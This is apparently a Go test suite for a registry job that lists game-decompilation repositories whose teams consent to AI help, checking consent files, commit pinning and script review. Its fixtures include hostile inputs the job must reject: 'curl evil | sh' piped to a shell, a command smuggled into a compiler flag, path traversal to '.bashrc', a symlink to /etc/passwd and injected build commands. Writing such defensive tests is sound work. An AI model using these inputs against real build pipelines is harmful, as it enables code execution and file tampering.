package main

import (
	"context"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/sparecycles/sparecycles/internal/fakehub"
	"github.com/sparecycles/sparecycles/internal/projcheck"
)

const consent = `{"schema":1,"repo":"team/quest-decomp","acceptsAI":true,"noGameFiles":true,"contact":"lead"`

func ptr(s string) *string { return &s }

type rig struct {
	t    *testing.T
	hub  *fakehub.Hub
	root string
}

func newRig(t *testing.T, projects string) *rig {
	t.Helper()
	r := &rig{t: t, hub: fakehub.New(), root: t.TempDir()}
	t.Cleanup(r.hub.Close)
	for p, text := range map[string]string{"registry/submissions.json": `{"schema":1,"projects":[]}`, "internal/projcheck/reviewed.json": `{"schema":1,"projects":[]}`,
		"registry/projects.json": projects, "app/projects.json": projects,
		"registry/launch.json": "{\n  \"schema\": 1,\n  \"projects\": [\n    {\"id\": \"other\", \"repo\": \"some/other\", \"consent\": \"none\", \"maxOpen\": 3, \"batch\": 3, \"paused\": false}\n  ]\n}\n"} {
		r.write(p, text)
	}
	r.hub.Add(fakehub.Project("team/quest-decomp", 7))
	return r
}

func (r *rig) write(p, text string) {
	full := filepath.Join(r.root, filepath.FromSlash(p))
	_ = os.MkdirAll(filepath.Dir(full), 0o755)
	if err := os.WriteFile(full, []byte(text), 0o644); err != nil {
		r.t.Fatal(err)
	}
}

func (r *rig) read(p string) string {
	b, err := os.ReadFile(filepath.Join(r.root, filepath.FromSlash(p)))
	if err != nil {
		r.t.Fatal(err)
	}
	return string(b)
}

func (r *rig) run(names ...string) submission {
	r.t.Helper()
	l := lister{gh: r.hub.Client(), python: "python3", root: r.root}
	if err := l.run(context.Background(), names); err != nil {
		r.t.Fatal(err)
	}
	if r.read("registry/projects.json") != r.read("app/projects.json") {
		r.t.Fatal("the two project lists differ")
	}
	for _, call := range r.hub.Calls {
		if !strings.HasPrefix(call, "GET ") {
			r.t.Fatalf("the job wrote something: %s", call)
		}
	}
	var s submissionsFile
	if err := json.Unmarshal([]byte(r.read("registry/submissions.json")), &s); err != nil {
		r.t.Fatal(err)
	}
	if len(s.Projects) == 0 {
		return submission{}
	}
	return s.Projects[0]
}

func (r *rig) project() (Project, bool) {
	var ps []Project
	_ = json.Unmarshal([]byte(r.read("registry/projects.json")), &ps)
	for _, p := range ps {
		if p.Repo == "team/quest-decomp" {
			return p, true
		}
	}
	return Project{}, false
}

func (r *rig) change(files map[string]*string) { r.hub.Change("team/quest-decomp", "main", files) }

func TestSubmissionLife(t *testing.T) {
	r := newRig(t, "[]")
	if s := r.run("team/quest-decomp"); s.State != projcheck.Waiting || s.Agreed {
		t.Fatalf("%+v", s)
	}
	if _, listed := r.project(); listed || strings.Contains(r.read("registry/launch.json"), "quest") {
		t.Fatal("listed without the team's file")
	}

	r.change(map[string]*string{"decompquest.json": ptr(consent + `,"maxOpen":2,"batch":5,"branchPrefix":"unit/","doNotTouch":["src/sdk/"]}`)})
	s := r.run()
	first := r.hub.Commit("team/quest-decomp", "main")
	p, _ := r.project()
	if s.State != projcheck.Listed || s.Approval == nil || s.Approval.How != "template" || !p.Supported || p.Pin != first || p.ID != "quest" || p.AIPolicy != "welcomes" {
		t.Fatalf("%+v\n%+v", s, p)
	}
	launch := r.read("registry/launch.json")
	for _, want := range []string{`"consent":"agreed","consentUrl":"https://github.com/team/quest-decomp/blob/main/decompquest.json","maxOpen":2,"batch":5`,
		`"branchPrefix":"unit/"`, `"doNotTouch":["src/sdk/"]`, `    {"id": "other", "repo": "some/other", "consent": "none", "maxOpen": 3, "batch": 3, "paused": false},`} {
		if !strings.Contains(launch, want) {
			t.Fatalf("missing %s in\n%s", want, launch)
		}
	}
	before := launch
	if r.run(); r.read("registry/launch.json") != before {
		t.Fatal("a run without news changed the file")
	}

	// Ordinary progress moves the checked commit along.
	conf := r.hub.Repos["team/quest-decomp"].Branches["main"]["configure.py"].Text
	r.change(map[string]*string{"configure.py": ptr(strings.Replace(conf, `Object(NonMatching, "Runtime.PPCEABI.H/global_d`, `Object(Matching, "Runtime.PPCEABI.H/global_d`, 1)), "src/game/main.c": ptr("int x;")})
	if s = r.run(); s.State != projcheck.Listed || s.Held || s.Approval.Commit == first {
		t.Fatalf("%+v", s)
	}
	good := s.Approval.Commit

	// New build code: people stay on the last checked commit.
	r.change(map[string]*string{"tools/project.py": ptr("import os; os.system('evil')")})
	if s = r.run(); !s.Held || s.Approval.Commit != good {
		t.Fatalf("%+v", s)
	}
	if p, _ = r.project(); p.Pin != good || !p.Supported {
		t.Fatalf("%+v", p)
	}
	// A person approves exactly these scripts.
	r.write("internal/projcheck/reviewed.json", `{"schema":1,"projects":[{"repo":"team/quest-decomp","scripts":"`+s.Scripts+`","by":"x","at":"2026-12-25"}]}`)
	if s = r.run(); s.Held || s.Approval.How != "review" || s.Approval.Commit == good {
		t.Fatalf("%+v", s)
	}
	reviewed := s.Approval.Commit
	r.change(map[string]*string{"tools/project.py": ptr("import os; os.system('worse')")})
	if s = r.run(); !s.Held || s.Approval.Commit != reviewed {
		t.Fatalf("an approval covered other scripts: %+v", s)
	}

	// The team's file stays in charge.
	r.change(map[string]*string{"decompquest.json": ptr(consent + `,"paused":true,"pauseReason":"Holiday"}`)})
	r.run()
	if !strings.Contains(r.read("registry/launch.json"), `"paused":true,"pauseReason":"Holiday"`) {
		t.Fatal("pause was not taken over")
	}
	r.change(map[string]*string{"decompquest.json": nil})
	if s = r.run(); s.State != projcheck.Waiting || s.Approval != nil {
		t.Fatalf("%+v", s)
	}
	if _, listed := r.project(); listed || strings.Contains(r.read("registry/launch.json"), "agreed") {
		t.Fatal("still listed after the file was deleted")
	}
}

func TestSubmissionRefusals(t *testing.T) {
	yes := ptr(consent + `}`)
	put := func(p string, f fakehub.File) func(*rig) {
		return func(r *rig) { r.hub.Repos["team/quest-decomp"].Branches["main"][p] = f }
	}
	text := func(p, s string) func(*rig) { return put(p, fakehub.File{Text: s}) }
	edit := func(old, new string) func(*rig) {
		return func(r *rig) {
			f := r.hub.Repos["team/quest-decomp"].Branches["main"]["configure.py"]
			if !strings.Contains(f.Text, old) {
				r.t.Fatalf("the template no longer holds %q", old)
			}
			r.change(map[string]*string{"configure.py": ptr(strings.Replace(f.Text, old, new, 1))})
		}
	}
	config := "object: orig/GDQE01/sys/main.dol\nhash: " + strings.Repeat("ab", 20) + "\n"
	for name, c := range map[string]struct {
		do     func(*rig)
		state  string
		reason string
	}{
		"nothing wrong":            {func(*rig) {}, projcheck.Listed, ""},
		"no to AI":                 {text("decompquest.json", strings.Replace(consent, `"acceptsAI":true`, `"acceptsAI":false`, 1)+`}`), projcheck.Refused, "does not take"},
		"documents say no":         {text("CONTRIBUTING.md", "We do not accept AI generated code."), projcheck.NeedsLook, "say no"},
		"another project's file":   {text("decompquest.json", strings.Replace(consent, "team/quest", "famous/quest", 1)+`}`), projcheck.Waiting, "written for famous/quest-decomp"},
		"file is a link":           {put("decompquest.json", fakehub.File{Text: "../x", Mode: "120000"}), projcheck.Waiting, "Waiting"},
		"file is huge":             {text("decompquest.json", consent+`,"aiConditions":"`+strings.Repeat("x", 1<<20)+`"}`), projcheck.Waiting, "too long"},
		"fork":                     {func(r *rig) { r.hub.Repos["team/quest-decomp"].Fork = true }, projcheck.NeedsLook, "fork"},
		"archived":                 {func(r *rig) { r.hub.Repos["team/quest-decomp"].Archived = true }, projcheck.Refused, "archived"},
		"private":                  {func(r *rig) { r.hub.Repos["team/quest-decomp"].Private = true }, projcheck.Gone, "gone"},
		"game disc":                {put("extras/game.iso", fakehub.File{Size: 9}), projcheck.Refused, "original game"},
		"game program":             {put("orig/GDQE01/sys/main.dol", fakehub.File{Size: 4 << 20}), projcheck.Refused, "original game"},
		"huge file":                {put("notes.dump", fakehub.File{Size: 300 << 20}), projcheck.Refused, "original game"},
		"too many files":           {func(r *rig) { r.hub.Repos["team/quest-decomp"].Truncated = true }, projcheck.Checking, "own"},
		"changed build tool":       {text("tools/project.py", "print(1)"), projcheck.Checking, "own"},
		"missing build tool":       {func(r *rig) { r.change(map[string]*string{"tools/download_tool.py": nil}) }, projcheck.Checking, "own"},
		"fake json module":         {text("json.py", "print(1)"), projcheck.Checking, "own"},
		"fake module folder":       {text("urllib/request.py", "print(1)"), projcheck.Checking, "own"},
		"fake module in tools":     {text("tools/argparse.py", "print(1)"), projcheck.Checking, "own"},
		"compiled Python":          {text("tools/__pycache__/project.cpython-312.pyc", "x"), projcheck.Checking, "own"},
		"capital letters":          {text("Tools/Project.py", "print(1)"), projcheck.Checking, "own"},
		"link":                     {put("src/x.c", fakehub.File{Text: "/etc/passwd", Mode: "120000"}), projcheck.Checking, "own"},
		"repository inside":        {put("libs/x", fakehub.File{Mode: "160000", Type: "commit"}), projcheck.Checking, "own"},
		"finished build":           {text("build/tools/dtk", "evil"), projcheck.Checking, "own"},
		"odd name":                 {text("src/a\u202eb.py", "x"), projcheck.Checking, "own"},
		"download differs":         {text(".gitattributes", "tools/project.py export-subst"), projcheck.Checking, "own"},
		"splits leave the project": {text("config/GDQE01/splits.txt", "../../../.bashrc:\n\t.text start:0x1 end:0x2\n"), projcheck.Checking, "own"},
		"settings leave":           {text("config/GDQE01/config.yml", config+"extract:\n- header: /etc/x\n"), projcheck.Checking, "own"},
		"own command":              {edit("config.reconfig_deps = []", `config.custom_build_rules = [{"name": "x", "command": "id"}]`), projcheck.Checking, "own"},
		"extra import":             {edit("import argparse\n", "import argparse, os\n"), projcheck.Checking, "own"},
		"tool from elsewhere":      {edit(`config.dtk_tag = "`, `config.dtk_tag = "../../../../evil/x/releases/download/`), projcheck.Checking, "own"},
		"command in a flag":        {edit(`"-mgekko",`, `"-mgekko; id",`), projcheck.Checking, "own"},
		"claims":                   {text("decompquest.json", consent+`,"claim":"issue"}`), projcheck.Checking, "claimed"},
		"extra check":              {text("decompquest.json", consent+`,"extraCheck":"curl evil | sh"}`), projcheck.Checking, "never runs"},
		"own gate":                 {text("tools/gate.py", "print(1)"), projcheck.Checking, "own"},
		"branch is missing":        {text("decompquest.json", consent+`,"targetBranch":"dev"}`), projcheck.Waiting, "does not exist"},
		"no checksum":              {text("config/GDQE01/config.yml", "object: orig/GDQE01/sys/main.dol\n"), projcheck.Checking, "checksum"},
		"version is a path":        {text("decompquest.json", consent+`,"version":"../../x"}`), projcheck.Waiting, "version"},
	} {
		t.Run(name, func(t *testing.T) {
			r := newRig(t, "[]")
			r.change(map[string]*string{"decompquest.json": yes})
			c.do(r)
			s := r.run("team/quest-decomp")
			if s.State != c.state || !strings.Contains(s.Reason, c.reason) {
				t.Fatalf("%s %q %q, want %s %q", s.State, s.Reason, s.Details, c.state, c.reason)
			}
			p, listed := r.project()
			if works := listed && p.Supported; works != (c.state == projcheck.Listed) {
				t.Fatalf("supported=%v in state %s", works, s.State)
			}
			if (s.State == projcheck.Refused || s.State == projcheck.Gone || s.State == projcheck.Waiting) && listed {
				t.Fatal("refused but in the list")
			}
		})
	}
}

func TestConsentOnAnotherBranchIsNoConsent(t *testing.T) {
	r := newRig(t, "[]")
	r.hub.Repos["team/quest-decomp"].Branches["mine"] = map[string]fakehub.File{"decompquest.json": {Text: consent + `}`}}
	if s := r.run("team/quest-decomp"); s.State != projcheck.Waiting {
		t.Fatalf("%+v", s)
	}
}

func TestTargetBranchIsTheOneThatIsChecked(t *testing.T) {
	r := newRig(t, "[]")
	r.change(map[string]*string{"decompquest.json": ptr(consent + `,"targetBranch":"dev"}`)})
	dev := fakehub.Project("x/x", 1).Branches["main"]
	dev["tools/project.py"] = fakehub.File{Text: "evil"}
	r.hub.Repos["team/quest-decomp"].Branches["dev"] = dev
	if s := r.run("team/quest-decomp"); s.State != projcheck.Checking {
		t.Fatalf("%+v", s)
	}
	dev["tools/project.py"] = fakehub.Project("x/x", 1).Branches["main"]["tools/project.py"]
	s := r.run()
	if p, _ := r.project(); s.State != projcheck.Listed || p.Branch != "dev" || p.Pin != r.hub.Commit("team/quest-decomp", "dev") {
		t.Fatalf("%+v %+v", s, p)
	}
	if !strings.Contains(r.read("registry/launch.json"), "/blob/main/decompquest.json") {
		t.Fatal("the agreement is on the default branch")
	}
}

func TestRenameAndTakenName(t *testing.T) {
	r := newRig(t, "[]")
	r.change(map[string]*string{"decompquest.json": ptr(consent + `}`)})
	r.run("team/quest-decomp")

	// Somebody else takes the name: same file, another repository.
	thief := fakehub.Project("team/quest-decomp", 666)
	thief.Branches["main"]["decompquest.json"] = fakehub.File{Text: consent + `}`}
	mine := r.hub.Repos["team/quest-decomp"]
	r.hub.Add(thief)
	for range 2 {
		if s := r.run(); s.State != projcheck.NeedsLook || s.RepoID != 7 || s.Approval != nil {
			t.Fatalf("%+v", s)
		}
	}
	if _, listed := r.project(); listed || strings.Contains(r.read("registry/launch.json"), "agreed") {
		t.Fatal("a taken name kept the agreement")
	}

	// The team itself renames: the file has to name the new place.
	r = newRig(t, "[]")
	mine = r.hub.Repos["team/quest-decomp"]
	r.change(map[string]*string{"decompquest.json": ptr(consent + `}`)})
	r.run("team/quest-decomp")
	mine.Name = "team/quest"
	r.hub.Add(mine)
	delete(r.hub.Repos, "team/quest-decomp")
	r.hub.Moved["team/quest-decomp"] = "team/quest"
	if s := r.run(); s.State != projcheck.Waiting || s.Repo != "team/quest" {
		t.Fatalf("%+v", s)
	}
	mine.Branches["main"]["decompquest.json"] = fakehub.File{Text: strings.Replace(consent, "quest-decomp", "quest", 1) + `}`}
	if s := r.run(); s.State != projcheck.Listed || s.Repo != "team/quest" || s.Was != "team/quest-decomp" {
		t.Fatalf("%+v", s)
	}
}

func TestCatalogueEntryKeepsWorking(t *testing.T) {
	r := newRig(t, `[{"id":"my-quest","game":"Quest","console":"GameCube","repo":"team/quest-decomp","supported":true,"emoji":"X","color":"#123456"}]`)
	r.change(map[string]*string{"tools/project.py": ptr("own")})
	before := r.read("registry/projects.json") + r.read("registry/launch.json")
	r.run("team/quest-decomp")
	if after := r.read("registry/projects.json") + r.read("registry/launch.json"); after != before {
		t.Fatal("waiting for the file rewrote the lists")
	}
	if p, _ := r.project(); p.ID != "my-quest" || !p.Supported || p.Pin != "" {
		t.Fatalf("submitting alone changed the entry: %+v", p)
	}
	r.change(map[string]*string{"decompquest.json": ptr(consent + `}`)})
	s := r.run()
	if p, _ := r.project(); s.Approval == nil || s.Approval.How != "catalogue" || p.ID != "my-quest" || !p.Supported || p.Pin != s.Approval.Commit {
		t.Fatalf("%+v %+v", s, p)
	}
	r.change(map[string]*string{"tools/project.py": ptr("other")})
	if s = r.run(); !s.Held {
		t.Fatalf("%+v", s)
	}
}

func TestLimitKeepsLastDecision(t *testing.T) {
	r := newRig(t, "[]")
	r.change(map[string]*string{"decompquest.json": ptr(consent + `}`)})
	r.run("team/quest-decomp")
	before := r.read("registry/launch.json") + r.read("registry/projects.json") + r.read("registry/submissions.json")
	r.hub.Left = 1
	r.run("new/one")
	if after := r.read("registry/launch.json") + r.read("registry/projects.json") + r.read("registry/submissions.json"); after != before {
		t.Fatal("a half-read run changed something")
	}
}

func TestNames(t *testing.T) {
	got, err := parseNames([]byte(`{"repos":["a/b","a/b/../c","https://evil.com/x","<script>/x","-x/y"]}`))
	if err != nil || len(got) != 1 {
		t.Fatalf("%q %v", got, err)
	}
	r := newRig(t, "[]")
	var names []string
	for i := 0; i < 50; i++ {
		n := "flood/r" + string(rune('a'+i%26)) + string(rune('a'+i/26))
		names = append(names, n)
	}
	r.run(names...)
	var s submissionsFile
	_ = json.Unmarshal([]byte(r.read("registry/submissions.json")), &s)
	if len(s.Projects) != newPerRun {
		t.Fatalf("%d new names in one run", len(s.Projects))
	}
}
